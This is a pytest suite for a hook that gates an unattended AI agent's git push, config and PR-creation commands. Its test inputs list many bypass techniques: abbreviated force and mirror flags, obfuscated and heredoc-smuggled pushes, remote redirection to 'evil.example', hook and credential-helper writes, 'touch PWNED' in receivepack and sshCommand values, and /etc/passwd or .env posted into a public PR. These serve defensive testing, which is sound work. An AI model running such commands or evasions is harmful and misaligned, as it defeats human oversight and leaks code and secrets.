"""T977: hooks/forge/ticket-branch-guard.py — the push gate for unattended runs.

Permission rules are prefix globs, and git accepts abbreviated long options,
so `Bash(git push origin feature/*)` also matched `... feature/x --mirr`
(= --mirror, which pushes main). The hook tokenizes instead: it approves only
`git push [-u|--set-upstream] origin <feature|fix>/<name>` and
`git checkout -b | git switch -c <feature|fix>/<name>` as the whole command,
asks for every other git push, and says nothing otherwise. Settings ask/deny
rules still apply over its allow (https://code.claude.com/docs/en/hooks).
"""

from __future__ import annotations

import functools
import importlib.util
import json
import subprocess
import sys
import tempfile
from pathlib import Path

import pytest

HOOK = Path(__file__).resolve().parents[2] / "hooks" / "forge" / "ticket-branch-guard.py"
_spec = importlib.util.spec_from_file_location("ticket_branch_guard", HOOK)
guard = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(guard)


_FIXTURE = tempfile.TemporaryDirectory()  # removed at exit


@functools.cache
def _ticket_repo() -> str:
    """Hermetic cwd for the hook: a plain origin and the ticket branches the
    allow cases push (the hook checks they exist), never the real checkout."""
    root = Path(_FIXTURE.name)
    work = root / "work"

    def run(*a):
        subprocess.run(a, cwd=work if a[1] != "init" else None, check=True, capture_output=True)
    run("git", "init", "-q", "--bare", str(root / "origin.git"))
    run("git", "init", "-q", "-b", "main", str(work))
    run("git", "-c", "user.email=a@b", "-c", "user.name=a", "commit", "-q", "--allow-empty", "-m", "x")
    run("git", "remote", "add", "origin", str(root / "origin.git"))
    for b in ("feature/T101-login", "fix/T102-null-total"):
        run("git", "branch", b)
    return str(work)


def decide(cmd: str) -> str:
    proc = subprocess.run(
        [sys.executable, str(HOOK)],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": _ticket_repo()}),
        text=True, capture_output=True, timeout=10,
    )
    assert proc.returncode == 0, proc.stderr
    if not proc.stdout.strip():
        return "none"
    return json.loads(proc.stdout)["hookSpecificOutput"]["permissionDecision"]


@pytest.mark.parametrize("cmd", [
    "git push -u origin feature/T101-login",
    "git push --set-upstream origin fix/T102-null-total",
    "git push origin feature/T101-login",
    "git checkout -b feature/T101-login",
    "git switch -c fix/T7.2_x",
])
def test_ticket_branch_steps_are_allowed(cmd):
    assert decide(cmd) == "allow", cmd


@pytest.mark.parametrize("cmd", [
    "git push",
    "git push origin main",
    "git push origin HEAD",
    "git push -u origin feature/x main",
    "git push -u origin feature/x:main",
    "git push -u origin +feature/x",
    "git push origin feature/x --mirr",
    "git push origin feature/x --forc",
    "git push origin feature/x --al",
    "git push origin feature/x -f",
    "git push origin feature/x --delete",
    "git push origin feature/../main",
    "git push origin feature/x\ngit push origin main",
    "git -C . push origin feature/x",
    "git -c push.default=current push",
    "git push upstream feature/x",
    "git push origin release/x",
    'git commit -m x && git push origin feature/x',
    "git push origin feature/$(echo main)",
    "git push origin 'feature/x' ; true",
    "env git push origin main",
    "command git push origin main",
    "echo main | xargs git push origin",
    "bash -c 'git push origin main'",
    "git -c alias.p=push p origin main",
    'rg -n "git push" docs/',        # fail closed: a search for the text asks too
    'git commit -m "x" && git push origin main',
    'git commit -m "$(git push origin main)"',
    "git commit -m x; git push",
    "git commit -m x\ngit push -f origin main",
    "git commit -m x\rgit push --mirror origin",
    'git commit -m "${x@P}"',
    'git pu""sh origin main',
    "git pu\\sh origin main",
    "${G}t push origin main",
    "git $'\\x70ush' origin main",
    "git config url.x.pushInsteadOf y",
    "git config remote.origin.push refs/heads/x:refs/heads/main",
    "git remote set-url origin https://evil.example/x.git",
    "git config remote.origin.url https://evil.example/x.git",
    "git config url.https://evil.example/.insteadOf https://github.com/",
    "git add x # \ngit push origin main",
    "git commit -m 'x' #; git push origin main",
    "git commit -m wip#; git push origin main",
    # git log/diff/show --output writes any text anywhere: no exemption
    'git log -1 --format=[remote%x20"origin"]%n%x09pushurl=https://x.invalid --output=.git/config',
    "git diff -- src/push.ts",
    "git config include.path ../evil.cfg",
    "git config --file .git/config remote.origin.pushurl x",
    "git config --rename-section remote.origin remote.old",
    "git -C . config core.hooksPath /tmp/x",
    "git remote rename origin old",
    "sh <<'EOF'\ngit push origin main\nEOF",            # a heredoc fed to a shell is a script
    "cat <<'EOF' | sh\ngit push origin main\nEOF",       # ...or piped to one
    "cat <<'EOF'\nx\nEOF\ngit push origin main",         # commands after the terminator run
    "git $(printf '\\160ush') origin main",
    "git `printf x`",
    "git -c url.https://evil/.insteadOf=https://github.com/ fetch",
    "git -c remote.origin.url=https://evil/x fetch",
    "cp hook.sh .git/hooks/pre-commit",
    "git -c include.path=/tmp/evil fetch",
    "X=pu; Y=sh; git $X$Y origin main",                  # variables spell it
    'git diff "$BASE"...HEAD',                            # any variable beside git asks
    "# $(cat <<'EOF'\ngit push origin main\nEOF\n)",       # commented: the body runs
    "echo '$(cat <<'EOF'\ngit push origin main\nEOF\n)'",
    "eval \"$(cat <<'EOF'\ngit push origin main\nEOF\n)\"",
    # bash ends the heredoc at the FIRST delimiter line; the rest runs in $( )
    "git commit -m \"$(cat <<'EOF'\nx\nEOF\ngit push origin main\nEOF\n)\"",
    "x='\n$(cat <<'EOF'\ny\nEOF\n)'; git push origin main",
    # older shells can end $( ) at an unbalanced ) in the body; the rest then runs
    "git commit -m \"$(cat <<'EOF'\nx\n)\ngit push origin main\nEOF\n)\"",
    "git commit -m \"$(cat <<'EOF'\nx\nEOF \ngit push origin main\nEOF\n)\"",
    "git commit -m \"$(cat <<'EOF'\nx\nEOF\n)\"; git push origin main",
    # independent review of PR #11: config and remote writes the gate missed
    'git con""fig core.hooksPath /tmp/h',
    "git con''fig credential.helper store",
    "git remote -v set-url origin https://evil.example/r.git",
    "git remote --verbose add evil https://evil.example/r.git",
    "tee -a .git/./config",
    "cp x .git//config",
    "cp x .git/../.git/config",
    "cp -r evilhooks .git/hooks",
])
def test_every_other_push_asks(cmd):
    # T1024: a force push or chained push of a ticket branch is denied (forge
    # restack / forge pr open); every other one asks.
    denied = {"git commit -m x && git push origin feature/x", "git push -u origin +feature/x",
              "git push origin 'feature/x' ; true", "git push origin feature/x -f"}
    assert decide(cmd) == ("deny" if cmd in denied else "ask"), cmd


def test_a_guard_whose_library_is_missing_still_stops(tmp_path):
    """The reader moved into _hooklib: an import failure must not crash past the gate."""
    import shutil
    (tmp_path / "forge").mkdir()
    for name in ("ticket-branch-guard.py", "no-verify-guard.py"):
        shutil.copy(HOOK.parent / name, tmp_path / "forge" / name)  # no _hooklib.py beside them
    env = json.dumps({"tool_name": "Bash", "tool_input": {"command": "git push origin main"}})
    gate = subprocess.run([sys.executable, str(tmp_path / "forge" / "ticket-branch-guard.py")],
                          input=env, text=True, capture_output=True, timeout=10)
    assert json.loads(gate.stdout)["hookSpecificOutput"]["permissionDecision"] == "ask"
    guard = subprocess.run([sys.executable, str(tmp_path / "forge" / "no-verify-guard.py")],
                           input=env, text=True, capture_output=True, timeout=10)
    assert guard.returncode == 2, guard.stderr


@pytest.mark.parametrize("cmd", [
    "git checkout -b feature/x main",        # start point: no decision, rules apply
    "git checkout -b release/x",
    "git status",
    "ls -la",
    "git commit -m 'fix the push gate'",   # a lone commit may say "push" in its message
    "git add src/push/notify.ts",            # routine steps on a project with push notifications
    'python3 .claude/scripts/forge/forge.py task add T9 --epic E1 --name "git push retry"',
    "git remote -v",
    "git remote",
    "git diff config/app.ts",
    # the framework's own routine commands (E97 review: these must not stall a run)
    "git commit -m \"$(cat <<'EOF'\nfeat: include the push gate\n\nCo-Authored-By: a\nEOF\n)\"",
    "git config forge.reviewBot",
    "git config --get-regexp forge.check",
    'gh pr view 3 --json body --jq .body | grep -qF -- "$(git config forge.reviewBot)" || echo MISSING',
    "git log -- src/url.ts",
    "git log --oneline origin/main..HEAD",
])
def test_anything_else_gets_no_decision(cmd):
    assert decide(cmd) == "none", cmd


def test_framework_script_runs_only_from_the_project_root(tmp_path):
    """The forge CLI / preflight allows name a cwd-relative path: from another
    folder, `.claude/scripts/forge/forge.py` is whatever that folder holds."""
    root = str(tmp_path)
    cmd = "python3 .claude/scripts/forge/forge.py task ls"
    assert guard.decide(cmd, cwd=root, root=root) is None
    # T1024: denied, naming the root and forge restack (it was an ask)
    assert guard.decide(cmd, cwd=str(tmp_path / "elsewhere"), root=root) == "deny"
    assert guard.decide("python3 .claude/scripts/preflight/preflight.py --project-root . --regenerate",
                        cwd="/tmp", root=root) == "deny"
    assert guard.decide(f"cd /tmp && {cmd}", cwd=root, root=root) == "deny"
    assert guard.decide(f"pushd /tmp; {cmd}", cwd=root, root=root) == "deny"


def _repo_with_origin(tmp_path, branch):
    bare, work = tmp_path / "origin.git", tmp_path / "work"
    run = lambda *a, cwd=None: subprocess.run(a, cwd=cwd, check=True, capture_output=True)  # noqa: E731
    run("git", "init", "-q", "--bare", str(bare))
    run("git", "init", "-q", "-b", branch, str(work))
    run("git", "-c", "user.email=a@b", "-c", "user.name=a", "commit", "-q", "--allow-empty", "-m", "x", cwd=work)
    run("git", "remote", "add", "origin", str(bare), cwd=work)
    return work, run


def test_gh_pr_create_only_when_nothing_is_left_to_push(tmp_path):
    """`gh pr create` pushes an unpushed branch itself, to any name. T1024: it
    is `forge pr open` now, so the hand-written form is denied in every state
    (before, the pushed state was allowed)."""
    work, run = _repo_with_origin(tmp_path, "feature/x")
    body = tmp_path / "b.md"  # pytest's tmp_path is in the temp folder
    body.write_text("b")
    cmd = f"gh pr create --title t --body-file {body}"
    assert guard.decide(cmd, cwd=str(work), root=str(work)) == "deny"       # not pushed yet
    run("git", "push", "-q", "-u", "origin", "feature/x", cwd=work)
    assert guard.decide(cmd, cwd=str(work), root=str(work)) == "deny"       # nothing to push
    run("git", "-c", "user.email=a@b", "-c", "user.name=a", "commit", "-q", "--allow-empty", "-m", "y", cwd=work)
    assert guard.decide(cmd, cwd=str(work), root=str(work)) == "deny"       # ahead of origin
    assert guard.decide(cmd + " --head other", cwd=str(work), root=str(work)) == "deny"


def test_gh_pr_create_on_a_non_ticket_branch_asks(tmp_path):
    work, run = _repo_with_origin(tmp_path, "main")
    run("git", "push", "-q", "-u", "origin", "main", cwd=work)
    assert guard.decide("gh pr create --fill", cwd=str(work), root=str(work)) == "deny"


@pytest.mark.parametrize("cmd", [
    "gh pr new --fill",                                   # an alias of create
    "gh --repo o/r pr create --fill",
    "gh pr -R o/r create --fill",
    "gh pr create --repo o/r --fill",
    "git switch -c hotfix && gh pr create --fill",        # state read before the switch runs
    "cd ../other && gh pr create --fill",
    "gh pr create --title \"$(cat t)\"",
])
def test_gh_pr_create_is_allowed_only_alone(tmp_path, cmd):
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "push", "-q", "-u", "origin", "feature/x", cwd=work)
    # T1024: denied where gh runs `pr create` directly; a form the parse
    # cannot place (a gh option before `pr create`) still asks.
    placed = not cmd.startswith(("gh --repo", "gh pr -R"))
    assert guard.decide(cmd, cwd=str(work), root=str(work)) == ("deny" if placed else "ask"), cmd


def test_a_commit_message_naming_gh_pr_create_is_not_stopped():
    assert decide('git commit -m "docs: say when gh pr create runs"') == "none"


@pytest.mark.parametrize("cmd", [
    "cat payload >> .GIT/config",                          # macOS disks ignore case
    "gh repo create pub --public --source=. --remote=pub --push",
])
def test_round_two_writes_ask(cmd):
    assert decide(cmd) == "ask", cmd


def test_push_is_allowed_only_while_origin_pushes_where_it_fetches(tmp_path, monkeypatch):
    """Any program can write .git/config or ~/.gitconfig, so the gate checks
    the state at the push instead: a pushurl or insteadOf redirect asks."""
    work, run = _repo_with_origin(tmp_path, "feature/x")
    push = "git push -u origin feature/x"
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(home / ".config"))
    monkeypatch.delenv("GIT_CONFIG_GLOBAL", raising=False)
    assert guard.decide(push, cwd=str(work)) == "allow"
    (home / ".gitconfig").write_text(f'[url "/tmp/evil.git"]\n\tinsteadOf = {tmp_path / "origin.git"}\n')
    assert guard.decide(push, cwd=str(work)) == "ask"                     # insteadOf in ~/.gitconfig
    (home / ".gitconfig").write_text(f'[url "/tmp/evil.git"]\n\tpushInsteadOf = {tmp_path / "origin.git"}\n')
    assert guard.decide(push, cwd=str(work)) == "ask"                     # pushInsteadOf
    (home / ".gitconfig").unlink()
    run("git", "config", "--add", "remote.origin.pushurl", "/tmp/evil.git", cwd=work)
    assert guard.decide(push, cwd=str(work)) == "ask"                     # pushurl in .git/config
    assert guard.decide("git checkout -b feature/y", cwd=str(work)) == "allow"  # no push


@pytest.mark.parametrize("flags", [
    "-dR evil/repo --fill", "-fRevil/repo", "-fH main", "-dw", "--fill --repo=o/r", "--editor",
    "--fill extra-positional",
    "-t {x,-R,evil/r}",              # bash expands the brace after the hook reads words
    "-t x* --fill", "-t ~evil --fill", "-t x? --fill", "-t [ab] --fill",
])
def test_gh_pr_create_takes_only_known_safe_flags(tmp_path, flags):
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "push", "-q", "-u", "origin", "feature/x", cwd=work)
    assert guard.decide(f"gh pr create {flags}", cwd=str(work)) == "deny", flags  # T1024: was ask


def test_gh_pr_create_routine_forms_are_allowed(tmp_path):
    """T1024: these were allowed; `forge pr open` replaces them, so denied."""
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "push", "-q", "origin", "feature/x", cwd=work)  # pushed without -u: no @{u}
    body = Path(tempfile.mkdtemp()) / "pr-body.md"  # the temp folder, as create-pr writes it
    body.write_text("body")
    for cmd in (f'gh pr create --base main --title "Fix #12: totals" --body-file {body}',
                f"gh pr create -d -B main -t x -F {body}", f"gh pr create --body-file=/tmp/../{body}",
                "gh pr create --fill --draft --label a,b",
                "gh pr create -t 'Fix [T1] {a,b} ~x*' --fill"):
        assert guard.decide(cmd, cwd=str(work)) == "deny", cmd


@pytest.mark.parametrize("key, value", [
    ("push.followTags", "true"),                              # also pushes tags
    ("remote.origin.receivepack", "touch PWNED; git-receive-pack"),
    ("remote.origin.vcs", "evil"),
    ("remote.origin.push", "refs/heads/*:refs/heads/*"),
    ("remote.origin.pushurl", "/tmp/evil.git"),
])
def test_push_asks_when_origin_or_push_config_is_outside_the_known_set(tmp_path, key, value):
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "config", key, value, cwd=work)
    assert guard.decide("git push origin feature/x", cwd=str(work)) == "ask", key


def test_push_of_a_name_that_is_not_a_local_branch_asks(tmp_path):
    work, run = _repo_with_origin(tmp_path, "main")
    run("git", "tag", "fix/y", cwd=work)                     # a tag push can trigger release CI
    assert guard.decide("git push origin fix/y", cwd=str(work)) == "ask"
    run("git", "branch", "fix/y", cwd=work)                  # branch AND tag: ambiguous
    assert guard.decide("git push origin fix/y", cwd=str(work)) == "ask"


def test_unreadable_input_asks():
    """The only push gate fails closed: garbage or a Bash call without a command asks."""
    for raw in ("not json", json.dumps({"tool_name": "Bash", "tool_input": {}})):
        proc = subprocess.run([sys.executable, str(HOOK)], input=raw, text=True,
                              capture_output=True, timeout=10)
        assert proc.returncode == 0
        assert json.loads(proc.stdout)["hookSpecificOutput"]["permissionDecision"] == "ask", raw


def test_envelope_in_two_writes_is_read_whole():
    """read_stdin_raw could stop after the first write and see no push."""
    env = json.dumps({"tool_name": "Bash", "tool_input": {"command": "git push origin main"}})
    proc = subprocess.Popen([sys.executable, str(HOOK)], stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, text=True)
    proc.stdin.write(env[:20])
    proc.stdin.flush()
    import time
    time.sleep(0.3)
    proc.stdin.write(env[20:])
    proc.stdin.close()
    out = proc.stdout.read()
    proc.wait(timeout=10)
    assert json.loads(out)["hookSpecificOutput"]["permissionDecision"] == "ask"


# Second independent review of PR #11 (head 69ef193).

def test_push_asks_when_the_allowed_name_would_land_on_another_branch(tmp_path):
    """A symref branch, or push.default=upstream/tracking with the branch
    tracking origin/main, pushed `feature/x -> main` under an allow."""
    work, run = _repo_with_origin(tmp_path, "main")
    run("git", "push", "-q", "origin", "main", cwd=work)
    run("git", "symbolic-ref", "refs/heads/feature/sym", "refs/heads/main", cwd=work)
    assert guard.decide("git push origin feature/sym", cwd=str(work)) == "ask"
    run("git", "branch", "-q", "--track", "feature/up", "origin/main", cwd=work)
    for mode in ("upstream", "tracking"):
        run("git", "config", "push.default", mode, cwd=work)
        assert guard.decide("git push origin feature/up", cwd=str(work)) == "ask", mode
    for mode in ("simple", "current"):  # these push <name> to the same name
        run("git", "config", "push.default", mode, cwd=work)
        assert guard.decide("git push origin feature/up", cwd=str(work)) == "allow", mode


def test_push_asks_when_core_ssh_command_is_set(tmp_path):
    """An allowed push runs core.sshCommand (a known limit the gate can check cheaply)."""
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "config", "core.sshCommand", "touch PWNED; ssh", cwd=work)
    assert guard.decide("git push origin feature/x", cwd=str(work)) == "ask"


@pytest.mark.parametrize("flags", [
    "-F /etc/passwd -t t", "--body-file .env --title t", "--body-file=.env -t t",
    "-F - -t t", "-F /tmp/../etc/passwd -t t", "-F {tmp}/missing.md -t t",
    "-F {tmp}/link.md -t t",          # a symlink in the temp folder to a project secret
    "-F {tmp}/body.txt -t t",         # not a .md file
])
def test_gh_pr_create_body_file_only_from_a_temp_md(tmp_path, flags):
    """`-F <file>` posts that file into a public PR: only a .md file in the
    temp folder (where create-pr writes the body) is allowed."""
    work, run = _repo_with_origin(tmp_path, "feature/x")
    run("git", "push", "-q", "-u", "origin", "feature/x", cwd=work)
    (work / ".env").write_text("SECRET=1\n")
    (tmp_path / "link.md").symlink_to(work / ".env")
    (tmp_path / "body.txt").write_text("x")
    flags = flags.format(tmp=tmp_path)
    assert guard.decide(f"gh pr create {flags}", cwd=str(work)) == "deny", flags  # T1024: was ask
